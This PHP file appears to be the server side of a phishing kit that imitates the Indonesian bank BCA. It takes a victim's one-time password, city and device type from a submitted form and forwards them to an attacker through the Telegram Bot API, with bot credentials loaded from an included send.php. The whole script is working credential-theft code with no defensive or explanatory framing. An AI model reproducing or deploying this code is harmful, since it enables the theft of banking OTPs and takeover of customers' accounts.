<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();
include "./send.php"; 
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $otp = $_POST['otp'] ?? '';
    $kota = $_POST['kota'] ?? 'Tidak diketahui';
    $deviceType = $_POST['deviceType'] ?? 'Tidak diketahui';


         if (!empty($otp)) {
        $message = "BCA\n\nOTP: $otp\n\n";
        $message .= "Location: $kota\n";
        $message .= "Device Type: $deviceType\n";
        

        $url = "https://api.telegram.org/bot$id_bot/sendMessage";
        $data = [
            'chat_id' => $telegram_id,
            'text' => $message,
            'parse_mode' => 'HTML',
        ];

        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
        $response = curl_exec($ch);

        if (curl_errno($ch)) {
            echo 'Error:' . curl_error($ch);
        }

        curl_close($ch);
    } else {
        echo "OTP is missing or invalid.";
    }
} else {
    echo "Invalid request method.";
}
?>